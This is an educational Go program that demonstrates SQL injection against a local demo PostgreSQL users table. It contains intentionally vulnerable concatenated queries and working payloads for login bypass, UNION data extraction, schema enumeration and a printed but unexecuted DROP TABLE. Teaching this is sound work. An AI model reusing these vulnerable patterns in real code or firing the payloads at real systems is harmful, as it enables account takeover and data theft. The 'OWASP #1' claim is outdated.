// SQL INJECTION — FOR EDUCATIONAL PURPOSES ONLY
//
// ⚠️  WARNING: This code demonstrates VULNERABLE patterns.
// ⚠️  NEVER use string concatenation to build SQL queries.
// ⚠️  This is for LEARNING how attacks work so you can PREVENT them.
//
// SQL injection occurs when user input is directly embedded into SQL
// statements without sanitization or parameterization. An attacker can
// manipulate the query structure to access, modify, or destroy data.

package main

import (
	"database/sql"
	"fmt"
	"log"
	"os"
	"strings"

	_ "github.com/lib/pq"
)

// User represents a user record
type User struct {
	ID       int
	Username string
	Password string
	Email    string
	Role     string
}

// ============================================================
// VULNERABLE FUNCTIONS — NEVER USE IN PRODUCTION
// ============================================================

// vulnerableSearchUser builds a query by concatenating user input.
// This is the ROOT CAUSE of SQL injection vulnerabilities.
func vulnerableSearchUser(db *sql.DB, username string) ([]User, error) {
	// ⚠️ DANGEROUS: User input is directly embedded in the query!
	query := "SELECT id, username, password, email, role FROM users WHERE username = '" + username + "'"

	fmt.Printf("  [VULNERABLE QUERY]: %s\n", query)

	rows, err := db.Query(query)
	if err != nil {
		return nil, fmt.Errorf("query error: %w", err)
	}
	defer rows.Close()

	var users []User
	for rows.Next() {
		var u User
		if err := rows.Scan(&u.ID, &u.Username, &u.Password, &u.Email, &u.Role); err != nil {
			return nil, fmt.Errorf("scan error: %w", err)
		}
		users = append(users, u)
	}
	return users, nil
}

// vulnerableLogin authenticates by concatenating credentials into SQL.
// This is catastrophically dangerous — it allows full authentication bypass.
func vulnerableLogin(db *sql.DB, username, password string) (bool, string, error) {
	// ⚠️ DANGEROUS: Both username and password are concatenated!
	query := "SELECT role FROM users WHERE username = '" + username + "' AND password = '" + password + "'"

	fmt.Printf("  [VULNERABLE QUERY]: %s\n", query)

	var role string
	err := db.QueryRow(query).Scan(&role)
	if err != nil {
		if err == sql.ErrNoRows {
			return false, "", nil
		}
		return false, "", fmt.Errorf("query error: %w", err)
	}
	return true, role, nil
}

// vulnerableDeleteUser deletes by concatenating the ID.
// An attacker can inject additional SQL statements.
func vulnerableDeleteUser(db *sql.DB, userID string) error {
	// ⚠️ DANGEROUS: ID is concatenated directly
	query := "DELETE FROM users WHERE id = " + userID

	fmt.Printf("  [VULNERABLE QUERY]: %s\n", query)

	_, err := db.Exec(query)
	return err
}

// vulnerableUpdateRole updates a user role by concatenating values.
func vulnerableUpdateRole(db *sql.DB, userID, newRole string) error {
	// ⚠️ DANGEROUS: Both values are concatenated
	query := "UPDATE users SET role = '" + newRole + "' WHERE id = " + userID

	fmt.Printf("  [VULNERABLE QUERY]: %s\n", query)

	_, err := db.Exec(query)
	return err
}

// ============================================================
// ATTACK DEMONSTRATIONS
// ============================================================

// demonstrateAttack shows what happens with malicious input
func demonstrateAttack(db *sql.DB) {
	fmt.Println(strings.Repeat("=", 70))
	fmt.Println("  SQL INJECTION ATTACK DEMONSTRATIONS")
	fmt.Println(strings.Repeat("=", 70))

	// ─── ATTACK 1: Authentication Bypass ───────────────────────
	fmt.Println("\n--- ATTACK 1: Authentication Bypass ---")
	fmt.Println("  Attacker enters: admin'--")
	fmt.Println("  The '--' comments out the rest of the query (password check)")
	fmt.Println("  Query becomes: SELECT role FROM users WHERE username = 'admin'--' AND password = '...'")

	users, err := vulnerableSearchUser(db, "admin'--")
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else if len(users) > 0 {
		fmt.Printf("  RESULT: Found %d user(s) — authentication BYPASSED!\n", len(users))
		for _, u := range users {
			fmt.Printf("    → User: %s, Role: %s, Password: %s\n", u.Username, u.Role, u.Password)
		}
	} else {
		fmt.Println("  RESULT: No users found (table may not exist yet)")
	}

	// ─── ATTACK 2: Dump All Records ────────────────────────────
	fmt.Println("\n--- ATTACK 2: Dump All Records (OR 1=1) ---")
	fmt.Println("  Attacker enters: ' OR '1'='1")
	fmt.Println("  Query becomes: SELECT * FROM users WHERE username = '' OR '1'='1'")
	fmt.Println("  Since '1'='1' is ALWAYS true, ALL rows are returned")

	users, err = vulnerableSearchUser(db, "' OR '1'='1")
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else if len(users) > 0 {
		fmt.Printf("  RESULT: Returned ALL %d users — data EXPOSED!\n", len(users))
		for _, u := range users {
			fmt.Printf("    → User: %s, Password: %s, Email: %s\n", u.Username, u.Password, u.Email)
		}
	} else {
		fmt.Println("  RESULT: No users found (table may not exist yet)")
	}

	// ─── ATTACK 3: Authentication Bypass (alternative) ─────────
	fmt.Println("\n--- ATTACK 3: Authentication Bypass (always-true condition) ---")
	fmt.Println("  Attacker enters username: ' OR 1=1 --")
	fmt.Println("  Query becomes: SELECT role FROM users WHERE username = '' OR 1=1 --' AND password = '...'")

	authenticated, role, err := vulnerableLogin(db, "' OR 1=1 --", "anything")
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else if authenticated {
		fmt.Printf("  RESULT: Logged in as role '%s' — full access!\n", role)
	} else {
		fmt.Println("  RESULT: Not authenticated (table may not exist yet)")
	}

	// ─── ATTACK 4: Data Exfiltration via UNION ────────────────
	fmt.Println("\n--- ATTACK 4: UNION-based Data Exfiltration ---")
	fmt.Println("  Attacker enters: ' UNION SELECT 1, username, password, email, role FROM users --")
	fmt.Println("  This appends a second query that extracts ALL user data")

	users, err = vulnerableSearchUser(db, "' UNION SELECT 1, username, password, email, role FROM users --")
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else if len(users) > 0 {
		fmt.Printf("  RESULT: Extracted %d records via UNION!\n", len(users))
	} else {
		fmt.Println("  RESULT: No data returned (table may not exist yet)")
	}

	// ─── ATTACK 5: Schema Enumeration ──────────────────────────
	fmt.Println("\n--- ATTACK 5: Database Schema Enumeration ---")
	fmt.Println("  Attacker enters: ' UNION SELECT 1, column_name, '', '', '' FROM information_schema.columns WHERE table_name='users' --")
	fmt.Println("  This reveals column names: id, username, password, email, role")

	users, err = vulnerableSearchUser(db, "' UNION SELECT 1, column_name, '', '', '' FROM information_schema.columns WHERE table_name='users' --")
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else if len(users) > 0 {
		fmt.Printf("  RESULT: Revealed %d column names!\n", len(users))
		for _, u := range users {
			fmt.Printf("    → Column: %s\n", u.Username)
		}
	} else {
		fmt.Println("  RESULT: No schema info (table may not exist yet)")
	}

	// ─── ATTACK 6: DROP TABLE ──────────────────────────────────
	fmt.Println("\n--- ATTACK 6: Destructive Attack (DROP TABLE) ---")
	fmt.Println("  WARNING: This would DESTROY the entire users table!")
	fmt.Println("  Attacker enters: 1; DROP TABLE users --")
	fmt.Println("  Query becomes: DELETE FROM users WHERE id = 1; DROP TABLE users --")
	fmt.Println()
	fmt.Println("  ⚠️  This attack is NOT executed to preserve the database.")
	fmt.Println("  ⚠️  In a real attack, all user data would be PERMANENTLY LOST.")
}

// ============================================================
// SETUP: Create a vulnerable test table
// ============================================================

func setupDatabase(db *sql.DB) error {
	// Create users table for testing
	_, err := db.Exec(`
		CREATE TABLE IF NOT EXISTS users (
			id SERIAL PRIMARY KEY,
			username VARCHAR(100) UNIQUE NOT NULL,
			password VARCHAR(255) NOT NULL,
			email VARCHAR(255),
			role VARCHAR(50) DEFAULT 'user'
		)
	`)
	if err != nil {
		return fmt.Errorf("create table error: %w", err)
	}

	// Clear existing data
	_, _ = db.Exec("DELETE FROM users")

	// Insert test users
	users := []struct {
		username, password, email, role string
	}{
		{"admin", "SuperSecret123!", "admin@company.com", "admin"},
		{"alice", "password123", "alice@example.com", "user"},
		{"bob", "bobsecure", "bob@example.com", "user"},
		{"charlie", "letmein", "charlie@example.com", "moderator"},
	}

	for _, u := range users {
		_, err := db.Exec(
			"INSERT INTO users (username, password, email, role) VALUES ($1, $2, $3, $4)",
			u.username, u.password, u.email, u.role,
		)
		if err != nil {
			return fmt.Errorf("insert error: %w", err)
		}
	}

	fmt.Println("✓ Test database created with 4 users")
	fmt.Println("  Users: admin, alice, bob, charlie")
	return nil
}

// ============================================================
// MAIN
// ============================================================

func main() {
	fmt.Println(strings.Repeat("⚠️ ", 20))
	fmt.Println("  SQL INJECTION — FOR EDUCATIONAL PURPOSES ONLY")
	fmt.Println(strings.Repeat("⚠️ ", 20))
	fmt.Println()
	fmt.Println("This program demonstrates VULNERABLE code patterns.")
	fmt.Println("NEVER use string concatenation for SQL queries in production!")
	fmt.Println()

	// Connect to PostgreSQL
	// Set DATABASE_URL environment variable or use default
	dbURL := os.Getenv("DATABASE_URL")
	if dbURL == "" {
		dbURL = "postgres://postgres:postgres@localhost:5432/security_demo?sslmode=disable"
	}

	db, err := sql.Open("postgres", dbURL)
	if err != nil {
		log.Fatalf("Failed to connect to database: %v", err)
	}
	defer db.Close()

	if err := db.Ping(); err != nil {
		log.Fatalf("Failed to ping database: %v\n"+
			"Make sure PostgreSQL is running and DATABASE_URL is set.\n"+
			"Example: DATABASE_URL=postgres://user:pass@localhost:5432/dbname?sslmode=disable",
			err)
	}

	fmt.Println("✓ Connected to PostgreSQL\n")

	// Setup test data
	if err := setupDatabase(db); err != nil {
		log.Fatalf("Setup error: %v", err)
	}
	fmt.Println()

	// Run attack demonstrations
	demonstrateAttack(db)

	// ─── SUMMARY ───────────────────────────────────────────────
	fmt.Println("\n" + strings.Repeat("=", 70))
	fmt.Println("  SUMMARY: Why This Is Dangerous")
	fmt.Println(strings.Repeat("=", 70))
	fmt.Println(`
  SQL injection is ranked #1 in the OWASP Top 10 web application
  security risks. It allows attackers to:

  1. BYPASS authentication → Access any account
  2. EXTRACT sensitive data → Steal passwords, emails, PII
  3. MODIFY data → Change roles, transfer funds, alter records
  4. DELETE data → Destroy tables, drop databases
  5. EXECUTE admin operations → Create users, grant permissions
  6. ESCAPE the database → Attack other systems on the network

  Real-world breaches caused by SQL injection:
  • Heartland Payment Systems (2008) — 130M credit cards exposed
  • Sony Pictures (2011) — 1M user accounts compromised
  • TalkTalk (2015) — 157,000 customer records stolen

  THE FIX: Use parameterized queries — see 02-sql-injection-fix/`)
}
